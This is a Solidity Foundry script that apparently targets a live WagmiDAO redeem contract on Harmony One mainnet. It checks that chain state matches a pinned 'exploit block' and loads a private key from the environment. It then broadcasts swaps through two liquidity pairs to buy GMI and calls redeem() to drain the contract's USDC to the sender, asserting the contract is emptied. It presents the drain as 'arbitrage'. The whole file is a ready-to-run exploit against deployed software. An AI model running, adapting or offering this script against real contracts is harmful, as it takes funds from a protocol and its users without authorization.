// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function startBroadcast() external;
    function stopBroadcast() external;
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWONE is IERC20 { function deposit() external payable; }
interface IPair is IERC20 {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}
interface IRedeem {
    function redeem(uint256 amount) external;
    function usdc() external view returns (address);
    function wagmi() external view returns (address);
    function ratio() external view returns (uint256);
}

/// @notice Guarded broadcast script for EX-431 WagmiDAO redeem-ratio arbitrage on Harmony One.
/// @dev Requires RPC_URL_HARMONY and PRIVATE_KEY in env; dry-run with --sender and no key works
///      only when the sender is funded; `run.sh dry-run` runs the local fork test instead.
contract WagmiRedeem {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant WONE = 0xcF664087a5bB0237a0BAd6742852ec6c8d69A27a;
    address constant GMI = 0x8750F5651AF49950b5419928Fecefca7c82141E3;
    address constant USDC = 0x985458E523dB3d53125813eD68c274899e9DfAb4;
    address constant PAIR_WONE_USDC = 0x14e505d9961Ee91AbC151da22D4DAcB1366e0EC1;
    address constant PAIR_GMI_USDC = 0x73919726cC9d988cEa1a378772e5f775dF33C049;
    address constant REDEEM = 0x0D4db79a2927de0bc1C7236aeEd9096c54306c3a;

    uint256 constant PIN_REDEEM_USDC = 692_000;              // 0.692 1USDC raw
    uint256 constant PIN_RATIO = 45_454_545_454_545;
    uint256 constant PIN_PAIR_USDC_RESERVE = 1_106_485;
    uint256 constant PIN_PAIR_WONE_RESERVE = 6_105_841_487_496_187_575;
    uint256 constant PIN_PAIR_GMI_RESERVE = 7_693_082_757_854_939_273_112_028;
    uint256 constant PIN_PAIR_GMI_USDC = 276_207_297;

    event Step(string name, uint256 a, uint256 b);

    function run() external {
        require(block.chainid == 1666600000, "wrong chain: Harmony One required (1666600000)");
        // Preflight state equality with pinned exploit block (abort on any state drift).
        require(IRedeem(REDEEM).usdc() == USDC, "redeem.usdc mismatch");
        require(IRedeem(REDEEM).wagmi() == GMI, "redeem.wagmi mismatch");
        require(IRedeem(REDEEM).ratio() == PIN_RATIO, "redeem.ratio changed");
        require(IERC20(USDC).balanceOf(REDEEM) == PIN_REDEEM_USDC, "redeem USDC balance changed");
        (uint112 rU0, uint112 rW1, ) = IPair(PAIR_WONE_USDC).getReserves();
        require(IPair(PAIR_WONE_USDC).token0() == USDC && IPair(PAIR_WONE_USDC).token1() == WONE, "pair order");
        require(rU0 == PIN_PAIR_USDC_RESERVE && rW1 == PIN_PAIR_WONE_RESERVE, "WONE/USDC reserves changed");
        (uint112 rG0, uint112 rU1, ) = IPair(PAIR_GMI_USDC).getReserves();
        require(IPair(PAIR_GMI_USDC).token0() == GMI && IPair(PAIR_GMI_USDC).token1() == USDC, "gmi pair order");
        require(rG0 == PIN_PAIR_GMI_RESERVE && rU1 == PIN_PAIR_GMI_USDC, "GMI/USDC reserves changed");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        if (pk != 0) vm.startBroadcast(pk); else vm.startBroadcast();

        // Exact pinned-path amounts (equivalent to broadcast/test/WagmiRedeemFork.t.sol).
        uint256 usdcOut = 2_000; // 0.002 1USDC bought with WONE
        uint256 woneIn = (uint256(rW1) * usdcOut * 1000) / ((uint256(rU0) - usdcOut) * 997) + 1;
        uint256 gmiOut = (usdcOut * 997 * uint256(rG0)) / (uint256(rU1) * 1000 + usdcOut * 997);
        uint256 gmiRequired = PIN_REDEEM_USDC * PIN_RATIO; // = 31,454,545,454,545,140,000 raw GMI
        require(gmiRequired / PIN_RATIO == PIN_REDEEM_USDC, "calc");
        require(gmiOut >= gmiRequired, "insufficient GMI");

        IWONE(WONE).deposit{value: 0.02 ether}();
        emit Step("wrap_one", 0.02 ether, IERC20(WONE).balanceOf(msg.sender));
        IERC20(WONE).transfer(PAIR_WONE_USDC, woneIn);
        IPair(PAIR_WONE_USDC).swap(usdcOut, 0, msg.sender, "");
        IERC20(USDC).transfer(PAIR_GMI_USDC, usdcOut);
        IPair(PAIR_GMI_USDC).swap(gmiOut, 0, msg.sender, "");
        IERC20(GMI).approve(REDEEM, gmiRequired);
        IRedeem(REDEEM).redeem(gmiRequired);
        require(IERC20(USDC).balanceOf(REDEEM) == 0, "redeem not drained");
        require(IERC20(USDC).balanceOf(msg.sender) == PIN_REDEEM_USDC, "unexpected USDC");
        emit Step("redeemed_usdc_raw", PIN_REDEEM_USDC, gmiOut - gmiRequired);
        vm.stopBroadcast();
    }
}
